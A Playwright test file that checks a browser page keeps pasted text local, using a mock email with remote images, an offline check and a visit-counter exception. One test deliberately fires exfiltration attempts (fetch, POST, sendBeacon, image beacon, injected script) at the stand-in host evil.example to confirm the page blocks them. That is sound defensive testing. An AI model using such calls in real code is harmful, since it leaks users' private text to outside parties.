// Checks the promise on the page: pasted text never leaves the browser.
import { test, before, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { readFile } from 'node:fs/promises';
import { chromium } from 'playwright-core';

const TYPES = { html: 'text/html; charset=utf-8', js: 'text/javascript', jpg: 'image/jpeg', woff2: 'font/woff2' };
const COUNTER = 'https://coderkuttappan.goatcounter.com/';
let server, base, browser, context, page, outside, reached;
before(async () => {
    server = createServer(async (req, res) => {
        const path = req.url.split('?')[0].slice(1) || 'index.html';
        try {
            const body = await readFile(new URL('../' + path, import.meta.url));
            res.setHeader('content-type', TYPES[path.split('.').pop()] || 'text/plain');
            res.end(body);
        } catch { res.statusCode = 404; res.end(); }
    });
    await new Promise(r => server.listen(0, '127.0.0.1', r));
    base = `http://127.0.0.1:${server.address().port}/`;
    browser = await chromium.launch({ channel: 'chrome' });
});
after(async () => { await browser?.close(); server?.close(); });
beforeEach(async () => {
    await context?.close();
    context = await browser.newContext();
    page = await context.newPage();
    reached = [];
    // Only requests the browser actually lets out get here
    await context.route(u => !u.href.startsWith(base), r => { reached.push(r.request().url()); return r.fulfill({ status: 200, body: '' }); });
    await page.goto(base);
    await page.waitForLoadState('networkidle');
});

const EMAIL = '<p>Dear Ravi</p><p style="background:url(https://sender.example/bg.png)">SECRETWORD here</p><img src="https://sender.example/logo.png?id=ravi" width="200" height="80" alt="logo"><p>Bye</p>';
const paste = () => page.evaluate(async html => {
    const data = new DataTransfer();
    data.setData('text/html', html);
    data.setData('text/plain', 'Dear Ravi SECRETWORD here Bye');
    const input = document.getElementById('input');
    input.value = 'Dear Ravi SECRETWORD here Bye';
    input.dispatchEvent(new ClipboardEvent('paste', { clipboardData: data }));
    await new Promise(r => setTimeout(r, 300));
    return document.getElementById('output-html').textContent;
}, EMAIL);

test('loading the page contacts no other site, except the visit counter', () => {
    assert.deepEqual(reached.filter(u => !u.startsWith(COUNTER)), []);
});
test('pasting an email with pictures contacts nobody', async () => {
    reached.length = 0;
    assert.match(await paste(), /SECRETWORD/);
    assert.deepEqual(reached, []);
});
test('the picture is still in what gets copied', async () => {
    await paste();
    assert.match(await page.evaluate(() => formattedHTML), /sender\.example\/logo\.png/);
});
test('the browser blocks attempts to send text out', async () => {
    reached.length = 0;
    const blocked = await page.evaluate(async () => {
        const tried = await Promise.allSettled([
            fetch('https://evil.example/?t=SECRETWORD'),
            fetch('https://evil.example/', { method: 'POST', body: 'SECRETWORD' }),
        ]);
        navigator.sendBeacon('https://evil.example/', 'SECRETWORD');
        new Image().src = 'https://evil.example/i.png?t=SECRETWORD';
        const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.append(s);
        await new Promise(r => setTimeout(r, 300));
        return tried.every(t => t.status === 'rejected');
    });
    assert.ok(blocked);
    assert.deepEqual(reached, []);
});
test('the dare holds: it works with the internet off', async () => {
    await context.setOffline(true);
    assert.match(await paste(), /SECRETWORD/);
    await page.click('text=How do I know?');
    assert.ok(await page.isVisible('#proof-title'));
    await page.keyboard.press('Escape');
    assert.ok(!await page.isVisible('#proof-title'));
});
